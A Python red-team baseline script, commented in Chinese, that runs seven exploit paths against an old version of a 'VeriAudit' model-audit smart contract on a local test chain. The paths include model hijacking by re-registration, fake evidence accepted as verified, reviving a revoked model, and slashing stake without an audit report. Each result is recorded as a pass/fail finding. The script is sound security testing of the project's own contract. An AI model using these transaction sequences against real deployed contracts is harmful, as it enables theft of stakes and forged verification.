# -*- coding: utf-8 -*-
"""优化前红队基线：对旧版 VeriAudit 合约复现真实掉包/伪造路径。

该脚本只使用旧合约已有函数（不依赖优化后的新 API），用于留下
“测试先于优化”的可核验失败基线。运行后应看到 vulnerable=true。
"""
from __future__ import annotations

import argparse
import json
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from sim import chain  # noqa: E402
from sim.signing import account, keccak_hex  # noqa: E402

MIN_STAKE = 10**16


def main(argv=None) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--rpc-url", default="http://127.0.0.1:8545")
    ap.add_argument("--contract-address", default="")
    ap.add_argument("--abi-path", default=str(ROOT / "experiments" / "abi.json"))
    ap.add_argument("--output", default=str(ROOT / "results" / "sim" / "baseline_before_optimization.json"))
    args = ap.parse_args(argv)
    address = args.contract_address
    if not address:
        address = json.loads((ROOT / "experiments" / "contract.json").read_text())["address"]
    w3 = chain.connect(args.rpc_url)
    c = chain.load_contract(w3, args.abi_path, address)
    owner, victim, attacker, verifier, unauthorized = (
        account(0), account(1), account(2), account(6), account(7))
    run = str(int(time.time() * 1000))
    exploits = []

    def send(fn, acct, value=0):
        return chain.send_tx(w3, fn, acct, value)

    # 1. 模型抢注/覆盖
    mid = keccak_hex(f"baseline-model-hijack-{run}")
    real_root = keccak_hex("baseline-real-root")
    send(c.functions.registerModel(mid, real_root, keccak_hex("manifest"), 1),
         victim, MIN_STAKE)
    evil_root = keccak_hex("baseline-evil-root")
    send(c.functions.registerModel(mid, evil_root, keccak_hex("evil-manifest"), 2),
         attacker, MIN_STAKE)
    m = chain.model_tuple(c, mid)
    exploits.append({
        "id": "model_hijack",
        "title": "任意地址重注册即可覆盖已登记模型的 root/publisher/version 并吞并原质押",
        "vulnerable": (m[2].lower() == attacker.address.lower() and
                       m[0].lower() == evil_root.lower()),
        "details": {
            "victim": victim.address, "attacker": attacker.address,
            "publisher_after": m[2], "root_after": m[0], "version_after": int(m[6]),
            "stake_after": int(m[4]),
        },
    })

    # 2. 白名单外地址自封 verifier + 空壳证据通过核验
    mid2 = keccak_hex(f"baseline-model-fake-{run}")
    send(c.functions.registerModel(mid2, real_root, keccak_hex("manifest2"), 1),
         victim, MIN_STAKE)
    rid = keccak_hex(f"baseline-req-{run}")
    send(c.functions.submitRequest(
        rid, mid2, keccak_hex("fake-input"), keccak_hex("fake-output")), attacker)
    fake_digest = keccak_hex("digest-of-nothing-at-all")
    whitelisted = bool(c.functions.verifiers(verifier.address).call())
    scope = (real_root, 1, 4, 999999999, verifier.address)
    send(c.functions.submitEvidence(rid, fake_digest, 3, scope), verifier)
    send(c.functions.verifyRequest(rid), attacker)
    r = chain.request_tuple(c, rid)
    ev = chain.normalize(c.functions.getEvidence(rid).call())
    exploits.append({
        "id": "fake_evidence_verified",
        "title": "非白名单地址自封 verifier，提交任意 digest + 行为类型 + ZK 环境声明，仍被置为 Verified",
        "vulnerable": (not whitelisted) and int(r[6]) == 2 and
                      r[7].lower() == fake_digest.lower(),
        "details": {
            "verifier": verifier.address, "verifier_whitelisted": whitelisted,
            "request_status": int(r[6]), "status_name": "Verified",
            "evidence_digest_onchain": r[7],
            "evidence_kind": int(ev[1]), "scope_env": int(ev[2][2]),
            "scope_max_skew": int(ev[2][3]),
        },
    })

    # 3. 撤销后模型仍可被任意地址重新激活
    mid3 = keccak_hex(f"baseline-model-revive-{run}")
    send(c.functions.registerModel(mid3, real_root, keccak_hex("manifest3"), 1),
         victim, MIN_STAKE)
    send(c.functions.revokeModel(mid3), victim)
    send(c.functions.registerModel(mid3, keccak_hex("revive-evil-root"),
                                   keccak_hex("revive-evil"), 2), attacker, MIN_STAKE)
    m3 = chain.model_tuple(c, mid3)
    exploits.append({
        "id": "revoked_model_hijack",
        "title": "已撤销模型可被攻击者重新登记并激活",
        "vulnerable": (bool(m3[5]) and
                       m3[2].lower() == attacker.address.lower()),
        "details": {"active_after": bool(m3[5]), "publisher_after": m3[2]},
    })

    # 4. 未授权 provider 可提交请求
    mid4 = keccak_hex(f"baseline-model-unauth-{run}")
    send(c.functions.registerModel(mid4, real_root, keccak_hex("manifest4"), 1),
         victim, MIN_STAKE)
    rid4 = keccak_hex(f"baseline-req-unauth-{run}")
    send(c.functions.submitRequest(
        rid4, mid4, keccak_hex("in"), keccak_hex("out")), unauthorized)
    r4 = chain.request_tuple(c, rid4)
    exploits.append({
        "id": "unauthorized_provider_request",
        "title": "未获模型发布者授权的地址也能提交请求（provider = msg.sender）",
        "vulnerable": (int(r4[6]) == 1 and
                       r4[3].lower() == unauthorized.address.lower()),
        "details": {"provider_recorded": r4[3]},
    })

    # 5. 无审计报告、无裁决期限，owner 可立刻罚没
    mid5 = keccak_hex(f"baseline-model-slash-{run}")
    send(c.functions.registerModel(mid5, real_root, keccak_hex("manifest5"), 1),
         victim, MIN_STAKE)
    rid5 = keccak_hex(f"baseline-req-slash-{run}")
    send(c.functions.submitRequest(
        rid5, mid5, keccak_hex("in"), keccak_hex("out")), attacker)
    stake_before = int(chain.model_tuple(c, mid5)[4])
    send(c.functions.openDispute(rid5), attacker, MIN_STAKE)
    resolve_ok = True
    try:
        send(c.functions.resolveDispute(rid5, True), owner)
    except Exception:
        resolve_ok = False
    m5 = chain.model_tuple(c, mid5)
    d5 = chain.normalize(c.functions.getDispute(rid5).call())
    exploits.append({
        "id": "immediate_slash_without_report",
        "title": "无任何欺诈审计报告，owner 在争议开启后立即 resolve(true) 即可罚没发布者质押",
        "vulnerable": (resolve_ok and bool(d5[4]) and bool(d5[5]) and
                       int(m5[4]) < stake_before),
        "details": {
            "resolve_succeeded": resolve_ok,
            "resolved": bool(d5[4]), "provider_fault": bool(d5[5]),
            "stake_before": stake_before, "stake_after": int(m5[4]),
            "has_audit_report_registry": chain.has_function(c, "getAuditReport"),
        },
    })

    # 6. 缺少提现函数
    exploits.append({
        "id": "no_withdraw",
        "title": "发布者质押没有提现路径",
        "vulnerable": not chain.has_function(c, "withdrawStake"),
        "details": {"has_withdrawStake": chain.has_function(c, "withdrawStake")},
    })

    # 7. 批量根没有消费方
    batch_root = keccak_hex(f"baseline-batch-{run}")
    send(c.functions.submitBatch(batch_root, 1000), attacker)
    exploits.append({
        "id": "batch_root_no_consumer",
        "title": "submitBatch 只记录任意 root/count，无包含证明/查询函数，也不绑定任何请求",
        "vulnerable": not any(chain.has_function(c, n) for n in
                              ("verifyBatchInclusion", "getBatchRoot", "getBatch")),
        "details": {"total_batches": int(c.functions.totalBatches().call())},
    })

    out = {
        "schema": "veriaudit.baseline_redteam.v1",
        "run_id": run,
        "created_at": int(time.time()),
        "contract_address": address,
        "exploits": exploits,
        "summary": {
            "total": len(exploits),
            "vulnerable": sum(1 for e in exploits if e["vulnerable"]),
        },
    }
    op = Path(args.output)
    op.parent.mkdir(parents=True, exist_ok=True)
    op.write_text(json.dumps(out, ensure_ascii=False, indent=2), encoding="utf-8")
    for e in exploits:
        print(f"[{'VULNERABLE' if e['vulnerable'] else 'not reproduced'}] {e['id']}: {e['title']}")
    print(f"\n{out['summary']['vulnerable']}/{out['summary']['total']} baseline exploits reproduced -> {op}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
